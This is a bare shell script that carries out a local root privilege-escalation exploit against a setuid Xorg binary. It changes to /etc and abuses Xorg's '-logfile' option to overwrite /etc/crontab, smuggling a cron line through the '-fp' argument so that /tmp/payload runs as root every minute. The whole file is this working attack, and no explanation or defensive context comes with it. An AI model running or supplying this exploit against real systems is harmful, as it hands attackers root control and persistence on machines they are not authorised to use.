#!/bin/sh
cd /etc
Xorg -fp "* * * * * root /tmp/payload" -logfile crontab :1 &
